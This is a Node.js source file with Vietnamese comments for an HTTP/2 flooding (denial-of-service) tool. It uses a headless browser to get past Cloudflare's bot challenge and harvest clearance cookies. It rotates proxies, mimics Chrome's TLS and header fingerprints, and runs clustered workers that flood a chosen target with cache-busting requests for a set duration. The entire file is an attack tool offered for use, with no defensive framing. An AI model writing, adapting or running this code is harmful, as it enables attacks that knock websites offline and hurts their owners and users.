const { chromium } = require('playwright');
const http2 = require('http2');
const tls = require('tls');
const cluster = require('cluster');
const url = require('url');
const crypto = require('crypto');
const fs = require('fs');
const os = require('os');
const { HttpsProxyAgent } = require('https-proxy-agent');
const { SocksProxyAgent } = require('socks-proxy-agent');

// === ĐỌC PROXY TỪ FILE ===
function loadProxiesFromFile(filePath) {
    try {
        if (!fs.existsSync(filePath)) {
            console.log(`[WARN] Proxy file ${filePath} not found. Running without proxies.`);
            return [];
        }
        const content = fs.readFileSync(filePath, 'utf8');
        const lines = content.split('\n').filter(line => line.trim() !== '');
        const proxies = [];
        
        for (const line of lines) {
            let proxy = line.trim();
            // Tự động thêm scheme nếu thiếu
            if (!proxy.startsWith('http://') && !proxy.startsWith('https://') && !proxy.startsWith('socks')) {
                proxy = 'http://' + proxy;
            }
            proxies.push(proxy);
        }
        
        console.log(`[PROXY] Loaded ${proxies.length} proxies from ${filePath}`);
        return proxies;
    } catch (e) {
        console.log(`[ERROR] Failed to load proxy file: ${e.message}`);
        return [];
    }
}

// === PROXY ROTATION ===
let PROXY_LIST = [];
let currentProxyIndex = 0;
let proxyFailCount = {};

function getNextProxy() {
    if (PROXY_LIST.length === 0) return null;
    
    // Tìm proxy chưa bị fail quá nhiều
    let attempts = 0;
    while (attempts < PROXY_LIST.length) {
        const proxy = PROXY_LIST[currentProxyIndex];
        currentProxyIndex = (currentProxyIndex + 1) % PROXY_LIST.length;
        
        // Nếu proxy bị fail > 5 lần, bỏ qua
        if (proxyFailCount[proxy] && proxyFailCount[proxy] > 5) {
            attempts++;
            continue;
        }
        return proxy;
    }
    
    // Nếu tất cả đều fail, reset counter và thử lại
    proxyFailCount = {};
    return PROXY_LIST[0];
}

function markProxyFailed(proxy) {
    if (!proxy) return;
    if (!proxyFailCount[proxy]) proxyFailCount[proxy] = 0;
    proxyFailCount[proxy]++;
    console.log(`[PROXY] Marked ${proxy} as failed (${proxyFailCount[proxy]}/6)`);
}

function parseProxy(proxyString) {
    if (!proxyString) return null;
    try {
        // Nếu không có scheme, mặc định http
        if (!proxyString.includes('://')) {
            proxyString = 'http://' + proxyString;
        }
        const parsed = new url.URL(proxyString);
        return {
            protocol: parsed.protocol.replace(':', ''),
            host: parsed.hostname,
            port: parseInt(parsed.port) || (parsed.protocol === 'socks5:' ? 1080 : 8080),
            username: parsed.username || null,
            password: parsed.password || null
        };
    } catch (e) {
        return null;
    }
}

function getProxyAgent(proxyString) {
    if (!proxyString) return null;
    const parsed = parseProxy(proxyString);
    if (!parsed) return null;
    
    if (parsed.protocol === 'socks5' || parsed.protocol === 'socks') {
        return new SocksProxyAgent(`socks5://${parsed.username ? parsed.username + ':' + parsed.password + '@' : ''}${parsed.host}:${parsed.port}`);
    } else {
        return new HttpsProxyAgent(`http://${parsed.username ? parsed.username + ':' + parsed.password + '@' : ''}${parsed.host}:${parsed.port}`);
    }
}

// === TLS OPTIONS ===
function getTlsOptions(parsedTarget) {
    return {
        ciphers: [
            'TLS_AES_128_GCM_SHA256',
            'TLS_AES_256_GCM_SHA384',
            'TLS_CHACHA20_POLY1305_SHA256',
            'ECDHE-ECDSA-AES128-GCM-SHA256',
            'ECDHE-RSA-AES128-GCM-SHA256',
            'ECDHE-ECDSA-AES256-GCM-SHA384',
            'ECDHE-RSA-AES256-GCM-SHA384'
        ].join(':'),
        sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256',
        groups: 'x25519:secp256r1:secp384r1',
        minVersion: 'TLSv1.2',
        maxVersion: 'TLSv1.3',
        secureOptions: crypto.constants.SSL_OP_NO_RENEGOTIATION |
                        crypto.constants.SSL_OP_NO_TICKET |
                        crypto.constants.SSL_OP_NO_SSLv2 |
                        crypto.constants.SSL_OP_NO_SSLv3 |
                        crypto.constants.SSL_OP_NO_COMPRESSION,
        rejectUnauthorized: false,
        servername: parsedTarget.host
    };
}

// === HEADER GENERATION ===
function generateHeaders(userAgent, cookieString, parsedTarget) {
    const chromeVersion = (userAgent.match(/Chrome\/(\d+)/) || [])[1] || '131';
    const brand = `"Google Chrome";v="${chromeVersion}", "Chromium";v="${chromeVersion}", "Not-A.Brand";v="99"`;
    return {
        ':method': 'GET',
        ':authority': parsedTarget.host,
        ':scheme': 'https',
        ':path': parsedTarget.path + '?_=' + Date.now() + Math.random().toString(36).substr(2, 6),
        'user-agent': userAgent,
        'cookie': cookieString,
        'sec-ch-ua': brand,
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'upgrade-insecure-requests': '1',
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
        'sec-fetch-site': 'none',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-user': '?1',
        'sec-fetch-dest': 'document',
        'accept-encoding': 'gzip, deflate, br',
        'accept-language': 'en-US,en;q=0.9',
        'referer': `https://${parsedTarget.host}/`
    };
}

// === PLAYWRIGHT BYPASS VỚI PROXY ===
async function getSessionViaPlaywright(target, proxyString = null) {
    let browser = null;
    try {
        const launchOptions = {
            headless: true,
            args: [
                '--no-sandbox',
                '--disable-setuid-sandbox',
                '--disable-gpu',
                '--window-size=1920,1080',
                '--disable-blink-features=AutomationControlled'
            ]
        };

        if (proxyString) {
            const parsed = parseProxy(proxyString);
            if (parsed) {
                launchOptions.args.push(`--proxy-server=${parsed.protocol}://${parsed.host}:${parsed.port}`);
            }
        }

        browser = await chromium.launch(launchOptions);
        const contextOptions = {
            userAgent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
        };

        if (proxyString) {
            const parsed = parseProxy(proxyString);
            if (parsed && parsed.username) {
                contextOptions.httpCredentials = {
                    username: parsed.username,
                    password: parsed.password
                };
            }
        }

        const context = await browser.newContext(contextOptions);
        const page = await context.newPage();
        
        page.setDefaultTimeout(45000);
        await page.goto(target, { waitUntil: 'domcontentloaded' });

        let cfCookie = null;
        for (let i = 0; i < 60; i++) {
            await page.waitForTimeout(500);
            const cookies = await context.cookies();
            cfCookie = cookies.find(c => c.name === 'cf_clearance');
            if (cfCookie) break;
        }

        if (!cfCookie) throw new Error('cf_clearance not found');

        const finalCookies = await context.cookies();
        const userAgent = await page.evaluate(() => navigator.userAgent);
        await browser.close();

        return {
            cookies: finalCookies,
            userAgent: userAgent,
            success: true,
            proxyUsed: proxyString
        };
    } catch (e) {
        if (browser) await browser.close();
        if (proxyString) markProxyFailed(proxyString);
        return { cookies: [], userAgent: '', success: false, proxyUsed: proxyString };
    }
}

async function getMultipleSessions(count, target) {
    const sessions = [];
    let consecutiveFailures = 0;
    
    for (let i = 0; i < count; i++) {
        let proxy = getNextProxy();
        let session = await getSessionViaPlaywright(target, proxy);
        
        if (!session.success && proxy) {
            console.log(`[BYPASS] Proxy ${proxy} failed, retrying without proxy...`);
            session = await getSessionViaPlaywright(target, null);
        }

        if (session.success) {
            sessions.push(session);
            consecutiveFailures = 0;
            console.log(`[BYPASS] Session ${i+1}/${count} obtained${session.proxyUsed ? ' via proxy' : ' (direct)'}`);
        } else {
            consecutiveFailures++;
            console.log(`[BYPASS] Session ${i+1}/${count} failed (${consecutiveFailures} consecutive failures)`);
            if (consecutiveFailures > 3) {
                console.log('[BYPASS] Too many failures, waiting 10s...');
                await new Promise(r => setTimeout(r, 10000));
                consecutiveFailures = 0;
            }
        }
        
        await new Promise(r => setTimeout(r, 1000 + Math.random() * 2000));
    }
    
    return sessions;
}

// === FLOOD WORKER ===
async function floodWorker(session, parsedTarget, ratePerSecond, durationMs) {
    const cookieString = session.cookies.map(c => `${c.name}=${c.value}`).join('; ');
    const baseTlsOpts = getTlsOptions(parsedTarget);
    const endTime = Date.now() + durationMs;
    let requestsSent = 0;

    while (Date.now() < endTime) {
        // Xoay proxy mỗi batch
        let proxy = getNextProxy();
        let tlsOpts = { ...baseTlsOpts };
        let connectOptions = {
            ...tlsOpts,
            port: 443,
            host: parsedTarget.host,
            ALPNProtocols: ['h2']
        };

        try {
            const client = http2.connect(parsedTarget.href, {
                createConnection: (authority, option) => {
                    return tls.connect(connectOptions);
                },
                settings: {
                    headerTableSize: 262144,
                    maxConcurrentStreams: 100,
                    initialWindowSize: 6291456,
                    maxHeaderListSize: 4096
                }
            });

            client.on('error', (err) => {
                if (proxy) markProxyFailed(proxy);
            });

            client.on('goaway', () => {
                client.destroy();
            });

            // Gửi batch requests
            const requestsPerBatch = Math.min(ratePerSecond, 10);
            const batchPromises = [];

            for (let i = 0; i < requestsPerBatch; i++) {
                const headers = generateHeaders(session.userAgent, cookieString, parsedTarget);
                const req = client.request(headers);
                
                const reqPromise = new Promise((resolve) => {
                    req.on('response', () => {
                        requestsSent++;
                        resolve();
                    });
                    req.on('error', () => {
                        requestsSent++;
                        if (proxy) markProxyFailed(proxy);
                        resolve();
                    });
                    req.on('close', () => resolve());
                    req.end();
                });
                
                batchPromises.push(reqPromise);
            }

            await Promise.all(batchPromises);
            client.destroy();

            const delay = 1000 / ratePerSecond * requestsPerBatch;
            await new Promise(r => setTimeout(r, delay));

        } catch (e) {
            if (proxy) markProxyFailed(proxy);
            await new Promise(r => setTimeout(r, 100));
        }
    }

    return requestsSent;
}

// === CLUSTER MASTER ===
if (cluster.isMaster) {
    const args = process.argv.slice(2);
    if (args.length < 5) {
        console.log('Usage: node hi.js <target> <timeSec> <ratePerSec> <threads> <proxy.txt>');
        console.log('Example: node hi.js https://example.com 60 100 8 proxy.txt');
        process.exit(1);
    }

    const target = args[0];
    const timeSec = parseInt(args[1]);
    const rate = parseInt(args[2]);
    const threads = parseInt(args[3]);
    const proxyFile = args[4];

    // Load proxies from file
    PROXY_LIST = loadProxiesFromFile(proxyFile);
    
    // Số session cần lấy = threads * 2 (để có dự phòng)
    const sessionCount = Math.max(threads * 2, 4);
    
    console.log(`[MASTER] Target: ${target}`);
    console.log(`[MASTER] Time: ${timeSec}s, Rate: ${rate} req/s, Threads: ${threads}`);
    console.log(`[MASTER] Proxies: ${PROXY_LIST.length}, Sessions: ${sessionCount}`);
    console.log('[MASTER] Obtaining sessions via Playwright...');
    
    const sessions = await getMultipleSessions(sessionCount, target);
    
    if (sessions.length === 0) {
        console.log('[ERROR] No valid sessions obtained. Exiting.');
        process.exit(1);
    }
    
    console.log(`[MASTER] Got ${sessions.length} valid sessions. Starting flood.`);

    const parsed = url.parse(target);
    let workers = [];
    let totalRequests = 0;
    let activeWorkers = 0;

    for (let i = 0; i < threads; i++) {
        const sessionIdx = i % sessions.length;
        const session = sessions[sessionIdx];
        const worker = cluster.fork();
        worker.send({ 
            session, 
            parsed, 
            rate, 
            duration: timeSec * 1000,
            workerId: i
        });
        workers.push(worker);
        activeWorkers++;
    }

    cluster.on('message', (worker, msg) => {
        if (msg.type === 'stats') {
            totalRequests += msg.requests || 0;
        }
        if (msg.type === 'done') {
            activeWorkers--;
            if (activeWorkers <= 0) {
                console.log(`[MASTER] All workers finished. Total requests: ${totalRequests}`);
            }
        }
        if (msg.type === 'workerReady') {
            // Worker sẵn sàng
        }
    });

    // Stats display
    const statsInterval = setInterval(() => {
        const elapsed = Math.floor((Date.now() - global.startTime) / 1000);
        const remaining = Math.max(0, timeSec - elapsed);
        process.stdout.write(`\r[STATS] Time: ${elapsed}s/${timeSec}s | Requests: ${totalRequests} | Rate: ${elapsed > 0 ? (totalRequests/elapsed).toFixed(1) : 0} req/s | Workers: ${activeWorkers}    `);
    }, 1000);
    global.startTime = Date.now();

    setTimeout(() => {
        clearInterval(statsInterval);
        console.log(`\n[MASTER] Attack finished. Total requests: ${totalRequests}`);
        workers.forEach(w => w.kill());
        process.exit(0);
    }, timeSec * 1000 + 3000);

} else {
    // === CLUSTER WORKER ===
    process.on('message', async (msg) => {
        const { session, parsed, rate, duration, workerId } = msg;
        
        process.send({ type: 'workerReady' });
        console.log(`[WORKER ${workerId}] Started with ${session.cookies.length} cookies`);
        
        const sent = await floodWorker(session, parsed, rate, duration);
        console.log(`[WORKER ${workerId}] Sent ${sent} requests.`);
        
        process.send({ type: 'stats', requests: sent });
        process.send({ type: 'done' });
        process.exit(0);
    });
}

// === XỬ LÝ LỖI TOÀN CỤC ===
process.on('uncaughtException', (err) => {
    // Bỏ qua lỗi
});
process.on('unhandledRejection', (err) => {
    // Bỏ qua lỗi
});